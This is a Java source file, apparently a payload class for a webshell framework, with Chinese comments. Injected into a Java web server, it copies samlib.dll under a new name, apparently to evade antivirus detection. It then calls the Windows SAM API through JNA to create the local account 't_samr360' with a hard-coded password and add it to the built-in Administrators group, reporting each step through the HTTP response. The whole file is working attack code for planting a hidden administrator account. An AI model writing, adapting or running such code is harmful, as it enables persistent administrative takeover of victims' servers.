import com.sun.jna.Function;
import com.sun.jna.Memory;
import com.sun.jna.NativeLibrary;
import com.sun.jna.Pointer;

/**
 * SamR 直调 v3（渐进式回显定位崩溃步骤）。链路同前：拷 samlib 副本→Connect→LookupDomain→OpenDomain→
 * CreateUser2→改密→OpenDomain(BUILTIN)→OpenAlias(544)→AddMemberToAlias。每步 flush。
 */
public class SamrAdd360E extends ClassLoader implements Runnable {
    public Object Request;
    public Object Response;
    public Object Session;
    private StringBuilder out = new StringBuilder();
    private Object so = null;

    public boolean equals(Object obj) {
        try {
            fillContext(obj);
            Object response = resp(obj);
            Object s = response.getClass().getMethod("getOutputStream", new Class[0]).invoke(response, new Object[0]);
            so = s;
            String user = "t_samr360";
            String pass = "Test1234!";
            String host = java.net.InetAddress.getLocalHost().getHostName();

            java.nio.file.Files.copy(java.nio.file.Paths.get("C:\\Windows\\System32\\samlib.dll"),
                    java.nio.file.Paths.get("C:\\t9s\\samlib_c360e.dll"),
                    java.nio.file.StandardCopyOption.REPLACE_EXISTING);
            NativeLibrary lib = NativeLibrary.getInstance("C:\\t9s\\samlib_c360e.dll");
            log("COPY-OK ");

            Memory hServer = new Memory(8);
            Memory fFalse = new Memory(1); fFalse.setByte(0, (byte) 0);
            int rc = lib.getFunction("SamConnect").invokeInt(new Object[]{null, hServer, Integer.valueOf(0x02000000), fFalse});
            log("SC=" + hex(rc) + " ");
            Pointer pServer = new Pointer(hServer.getLong(0));

            Memory pDomSid = new Memory(8);
            Memory cOut = new Memory(4);
            Memory uDomain = ustr(host);
            rc = lib.getFunction("SamLookupDomainInSamServer").invokeInt(new Object[]{pServer, uDomain, pDomSid, cOut});
            log("LU=" + hex(rc) + " ");
            Pointer domainSid = pDomSid.getPointer(0);
            byte[] dsid = domainSid.getByteArray(0, 20);

            Memory hDomain = new Memory(8);
            rc = lib.getFunction("SamOpenDomain").invokeInt(new Object[]{pServer, Integer.valueOf(0x02000000), domainSid, hDomain});
            log("OD=" + hex(rc) + " ");
            Pointer pDomain = new Pointer(hDomain.getLong(0));

            Memory hUser = new Memory(8);
            Memory granted = new Memory(4);
            Memory rid = new Memory(4);
            Pointer pUser = null;
            int userRid = 0;
            try {
                rc = lib.getFunction("SamCreateUser2InDomain").invokeInt(new Object[]{pDomain, Integer.valueOf(0x0F07FF), Integer.valueOf(0x10), ustr(user), hUser, granted, rid});
                log("CU2=" + hex(rc) + " rid=" + rid.getInt(0) + " ");
                pUser = new Pointer(hUser.getLong(0));
                userRid = rid.getInt(0);
            } catch (Throwable cu2) {
                log("CU2=" + cu2.toString() + " ");
                try {
                    rc = lib.getFunction("SamCreateUserInDomain").invokeInt(new Object[]{pDomain, Integer.valueOf(0x0F07FF), ustr(user), hUser, rid});
                    log("CU1=" + hex(rc) + " rid=" + rid.getInt(0) + " ");
                    pUser = new Pointer(hUser.getLong(0));
                    userRid = rid.getInt(0);
                } catch (Throwable cu1) {
                    log("CU1=" + cu1.toString() + " ");
                }
            }

            Memory uEmpty = ustr("");
            try {
                rc = lib.getFunction("SamiChangePasswordUser2").invokeInt(new Object[]{null, uDomain, ustr(user), uEmpty, ustr(pass), Integer.valueOf(0)});
            } catch (Throwable pw1) {
                try {
                    rc = lib.getFunction("SamChangePasswordUser2").invokeInt(new Object[]{null, uDomain, ustr(user), uEmpty, ustr(pass)});
                } catch (Throwable pw2) {
                    rc = 0xC0000090; // STATUS_INVALID_PARAMETER 类标记
                    log("PWF=" + pw1.toString() + "/" + pw2.toString() + " ");
                }
            }
            log("PW=" + hex(rc) + " ");

            byte[] builtin = new byte[20];
            builtin[0] = 1; builtin[1] = 1;
            builtin[7] = 5;
            builtin[8] = 32; builtin[9] = 2;
            Memory mBuiltin = new Memory(20); mBuiltin.write(0, builtin, 0, 20);
            Memory hBuiltin = new Memory(8);
            rc = lib.getFunction("SamOpenDomain").invokeInt(new Object[]{pServer, Integer.valueOf(0x02000000), mBuiltin, hBuiltin});
            log("OB=" + hex(rc) + " ");
            Pointer pBuiltin = new Pointer(hBuiltin.getLong(0));

            Memory hAlias = new Memory(8);
            rc = lib.getFunction("SamOpenAlias").invokeInt(new Object[]{pBuiltin, Integer.valueOf(0x02000000), Integer.valueOf(544), hAlias});
            log("OA=" + hex(rc) + " ");
            Pointer pAlias = new Pointer(hAlias.getLong(0));

            byte[] usid = new byte[24];
            System.arraycopy(dsid, 0, usid, 0, 20);
            usid[1] = 4;
            usid[20] = (byte) (userRid & 0xff); usid[21] = (byte) ((userRid >> 8) & 0xff);
            usid[22] = (byte) ((userRid >> 16) & 0xff); usid[23] = (byte) ((userRid >> 24) & 0xff);
            Memory mUserSid = new Memory(24); mUserSid.write(0, usid, 0, 24);
            rc = lib.getFunction("SamAddMemberToAlias").invokeInt(new Object[]{pAlias, mUserSid});
            log("AM=" + hex(rc) + " ");

            try { lib.getFunction("SamCloseHandle").invokeInt(new Object[]{pUser}); } catch (Throwable e) {}
            try { lib.getFunction("SamCloseHandle").invokeInt(new Object[]{pAlias}); } catch (Throwable e) {}
            try { lib.getFunction("SamCloseHandle").invokeInt(new Object[]{pDomain}); } catch (Throwable e) {}
            try { lib.getFunction("SamCloseHandle").invokeInt(new Object[]{pBuiltin}); } catch (Throwable e) {}
            try { lib.getFunction("SamCloseHandle").invokeInt(new Object[]{pServer}); } catch (Throwable e) {}
            log("DONE");
            flush();
        } catch (Throwable e) {
            try {
                log("SAMR_ERR:" + e.toString());
                flush();
            } catch (Throwable e2) {}
        }
        return true;
    }

    private void log(String s) throws Exception {
        out.append(s);
        flush();
    }

    private void flush() throws Exception {
        if (so != null) {
            so.getClass().getMethod("write", new Class[]{byte[].class}).invoke(so, new Object[]{out.toString().getBytes("UTF-8")});
            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
        }
    }

    private static String hex(int v) { return "0x" + Integer.toHexString(v); }

    private static Memory ustr(String s) throws Exception {
        byte[] w = new byte[(s.length() + 1) * 2];
        for (int i = 0; i < s.length(); ++i) {
            char c = s.charAt(i);
            w[i * 2] = (byte) c;
            w[i * 2 + 1] = (byte) (c >> 8);
        }
        Memory buf = new Memory(w.length);
        buf.write(0, w, 0, w.length);
        Memory u = new Memory(16);
        u.setShort(0, (short) (s.length() * 2));
        u.setShort(2, (short) (s.length() * 2 + 2));
        java.lang.reflect.Field pf = Pointer.class.getDeclaredField("peer");
        pf.setAccessible(true);
        u.setLong(8, pf.getLong(buf));
        return u;
    }

    private Object resp(Object obj) throws Exception {
        return obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
    }

    private void fillContext(Object obj) throws Exception {
        String cn = obj.getClass().getName();
        if (cn.indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            java.util.Map m = (java.util.Map) obj;
            this.Session = m.get("session");
            this.Response = m.get("response");
            this.Request = m.get("request");
        }
    }

    public void run() {
    }
}
